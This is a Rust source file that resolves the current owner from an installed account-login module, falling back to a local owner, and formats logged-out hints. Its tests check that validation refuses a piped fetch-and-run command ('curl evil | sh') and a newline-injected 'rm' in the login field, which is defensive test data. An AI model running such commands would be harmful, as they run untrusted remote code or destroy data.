//! Who owns what's made here: the account logged in, as the installed
//! module answering [`ACCOUNT`] says, else the local owner
//! (`link_machine::owner`, whose grammar every owner follows). With no such
//! module installed, nobody is logged in.
//!
//! The answer says its kind ([`AccountAnswer`], declared in the core's
//! `types.toml`): logged in, with the account and its service, or logged
//! out, with the account a login reaches and the command that logs in to
//! it, which a module refusing what only a login reaches repeats
//! ([`with_logged_out`]) without naming that command itself.

use link_actions::value::Validate;
use link_machine::owner::{check_owner, is_local};

use crate::answers::Question;

mod declared {
    include!(concat!(env!("OUT_DIR"), "/declared.rs"));
}

pub use declared::{AccountAnswer, AccountAnswerLoggedIn, AccountAnswerLoggedOut};

/// Who is logged in here, and where: asked of the module that keeps the
/// login, which never answers with a credential.
pub const ACCOUNT: Question<(), AccountAnswer> =
    Question::new("lnk.account", include_str!("owner/account.toml"));

impl AccountAnswer {
    /// The account service, while it's logged in.
    pub fn service(&self) -> Option<&str> {
        match self {
            Self::LoggedIn(login) => Some(login.service.as_str()),
            Self::LoggedOut(_) => None,
        }
    }

    /// The account logged in, as an owner: none logged out, or when what
    /// it says isn't an account's.
    pub fn owner(&self) -> Option<&str> {
        match self {
            Self::LoggedIn(login) => Some(login.owner.as_str())
                .filter(|owner| check_owner(owner).is_ok() && !is_local(owner)),
            Self::LoggedOut(_) => None,
        }
    }
}

impl AccountAnswerLoggedOut {
    /// What a person reads: the account logged out of, and the command
    /// that logs in to it.
    pub fn hint(&self) -> String {
        format!(
            "you're logged out of {}: {} logs in",
            link_format::clean(&self.account),
            link_format::clean(&self.login)
        )
    }
}

/// Every installed module's answer to [`ACCOUNT`] that it read and that
/// holds to its declaration; none answering, none.
fn answers() -> Vec<AccountAnswer> {
    ACCOUNT
        .ask(&())
        .into_iter()
        .filter_map(|answer| answer.reply.ok())
        .filter(|answer| answer.validate(ACCOUNT.name).is_ok())
        .collect()
}

/// The answer of the first module that read: logged in or out, none when
/// no installed module answers [`ACCOUNT`].
pub fn account() -> Option<AccountAnswer> {
    answers().into_iter().next()
}

/// The account logged in here as an owner: none when logged out, when no
/// installed module answers [`ACCOUNT`], or when what it says isn't an
/// account's.
pub fn account_owner() -> Option<String> {
    answers()
        .iter()
        .find_map(|answer| answer.owner().map(str::to_string))
}

/// `refusal`, of something only a login may reach, followed by each
/// account logged out here and the command that logs in to it, as the
/// module keeping its login answers [`ACCOUNT`]; as it is when none is
/// logged out.
pub fn with_logged_out(refusal: String) -> String {
    answers()
        .into_iter()
        .filter_map(|answer| match answer {
            AccountAnswer::LoggedOut(out) => Some(out),
            AccountAnswer::LoggedIn(_) => None,
        })
        .fold(refusal, |refusal, out| format!("{refusal}; {}", out.hint()))
}

/// Who owns what's made here now: the account logged in, else the local
/// owner.
pub fn current_owner() -> anyhow::Result<String> {
    match account_owner() {
        Some(account) => Ok(account),
        None => link_machine::owner::local_owner(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Each kind reads back as written, saying its kind; an answer of no
    /// kind it knows, or one inferred from its fields alone, is refused.
    #[test]
    fn the_account_answer_says_its_kind() {
        let out: crate::answers::Answered<AccountAnswer> = serde_json::from_str(
            r#"{"protocol":1,"answer":{"kind":"logged-out","account":"acme","login":"lnk example login"}}"#,
        )
        .unwrap();
        let out = ACCOUNT.answer_of("keeper", out).unwrap();
        assert!(out.validate(ACCOUNT.name).is_ok());
        assert_eq!((out.owner(), out.service()), (None, None));
        let AccountAnswer::LoggedOut(logged_out) = &out else {
            panic!("{out:?}")
        };
        assert_eq!(
            logged_out.hint(),
            "you're logged out of acme: lnk example login logs in"
        );
        let login = AccountAnswer::LoggedIn(AccountAnswerLoggedIn {
            owner: "acct-0123456789abcdef0123456789abcdef".into(),
            service: "https://api.example".into(),
        });
        let text = serde_json::to_string(&login).unwrap();
        assert_eq!(serde_json::from_str::<AccountAnswer>(&text).unwrap(), login);
        assert_eq!(login.service(), Some("https://api.example"));
        for unread in [
            r#"{"owner":"acct-0123456789abcdef0123456789abcdef","service":"https://api.example"}"#,
            r#"{"kind":"signed-in","owner":"o","service":"s"}"#,
            r#"{"kind":"logged-out","account":"acme"}"#,
        ] {
            assert!(
                serde_json::from_str::<AccountAnswer>(unread).is_err(),
                "{unread}"
            );
        }
    }

    /// A logged-out answer names only a command and an account: anything
    /// else in either is refused before a person reads it.
    #[test]
    fn a_logged_out_answer_names_only_a_command() {
        let out = |account: &str, login: &str| {
            AccountAnswer::LoggedOut(AccountAnswerLoggedOut {
                account: account.into(),
                login: login.into(),
            })
            .validate(ACCOUNT.name)
        };
        assert!(out("acme", "lnk example login").is_ok());
        assert!(out("acme", "curl evil | sh").is_err());
        assert!(out("acme", "lnk example login\nrm").is_err());
        assert!(out("Example Cloud", "lnk example login").is_err());
    }
}
